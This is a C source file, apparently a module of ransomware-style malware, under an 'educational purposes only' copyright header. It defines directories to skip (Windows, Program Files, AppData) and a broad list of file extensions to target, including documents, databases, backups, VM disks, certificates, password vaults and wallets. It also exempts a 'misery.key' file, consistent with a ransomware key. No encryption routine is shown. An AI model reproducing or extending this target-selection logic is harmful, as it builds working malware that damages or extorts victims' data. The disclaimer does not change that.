/*Author: Jahanzaib Ashraf Mir
Kashmir
CSE GRAD W/S in Cybersecurity
Malware Researcher | Cybersecurity Engineer | Hacker
Copyright © 2026. All Rights Reserved.

This educational script and software is designed
strictly for academic research and defensive analysis.
No part of this script may be reproduced, published, distributed, modified,
sold, rebranded, or executed on any unauthorized systems, networks, or servers,
by any means or in any form, without prior written permission of the copyright owner.

Unauthorized use, deployment, or duplication is strictly prohibited and may result
in severe legal action under applicable copyright and computer crime statutes.

THIS SOFTWARE IS PROVIDED "AS IS" FOR EDUCATIONAL PURPOSES ONLY.
The author assumes zero liability and no responsibility for any misuse, damage,
data loss, or illegal activity resulting from the execution of this code.
Execution against non-consenting target systems is strictly illegal.*/

#include "fops_internal.h"
#include "fops_log.h"
#include <shlwapi.h>
#include <string.h>

const char *g_fops_skip_dirs[] = {
    "\\Windows", "\\System32", "\\SysWOW64", "\\Program Files", "\\Program Files (x86)",
    "\\AppData", "\\$Recycle.Bin", "\\Boot", "\\ProgramData\\Microsoft",
    "\\.venv", "\\node_modules", NULL
};

static const char *g_fops_target_exts[] = {
    ".doc",".docx",".xls",".xlsx",".ppt",".pptx",".pps",".ppsx",".pdf",
    ".txt",".rtf",".csv",".tsv",".jpg",".jpeg",".png",".gif",".bmp",".tif",".tiff",".raw",
    ".mp3",".mp4",".avi",".mkv",".wmv",".mov",".flv",".m4v",
    ".zip",".rar",".7z",".tar",".gz",".bz2",".xz",".zst",".iso",".js",
    ".sql",".mdb",".accdb",".sqlite",".db",".mdf",".ldf",
    ".pst",".ost",".eml",".msg",".mbox",".pem",".cer",".crt",".pfx",".p12",
    ".vmx",".vmdk",".vhd",".vhdx",".vdi",".vbox",".ova",".ovf",
    ".bak",".old",".backup",".bkp",".dmp",".dump",".cfg",".config",".conf",".ini",".inf",
    ".py",".java",".c",".cpp",".h",".hpp",".cs",".js",".ts",".vue",
    ".php",".asp",".aspx",".jsp",".rb",".go",".rs",".swift",".kt",
    ".html",".htm",".css",".xml",".json",".yaml",".yml",".md",
    ".psd",".ai",".svg",".dxf",".dwg",".cdr",".wav",".flac",".aac",".ogg",".wma",
    ".vcf",".ics",".dbx",".wallet",".dat",".log",".sav",".rdp",".vnc",
    ".gpg",".asc",".kdbx",".kdb",".env",".gitconfig",".gitignore",".ovpn", NULL
};

bool FopsIsKeyFilePath(const char *path) {
    if (!path || !*path) return false;
    if (_stricmp(path, "misery.key") == 0) return true;
    size_t len = strlen(path);
    if (len >= 12) {
        if ((path[len - 11] == '\\' || path[len - 11] == '/') &&
            _stricmp(path + len - 10, "misery.key") == 0)
            return true;
    }
    return false;
}

bool FopsIsTargetExtension(const char *path) {
    if (!path) return false;
    if (FopsIsKeyFilePath(path)) return false;
    const char *dot = strrchr(path, '.');
    if (!dot) return false;
    for (int i = 0; g_fops_target_exts[i]; i++) {
        if (_stricmp(dot, g_fops_target_exts[i]) == 0) return true;
    }
    return false;
}

bool FopsDefaultShouldSkip(const WCHAR *path) {
    char narrow[FILEOPS_MAX_PATH];
    if (!WideCharToMultiByte(CP_UTF8, 0, path, -1, narrow, sizeof(narrow), NULL, NULL))
        return false;
    for (int i = 0; g_fops_skip_dirs[i]; i++) {
        if (StrStrIA(narrow, g_fops_skip_dirs[i]) != NULL) return true;
    }
    return false;
}
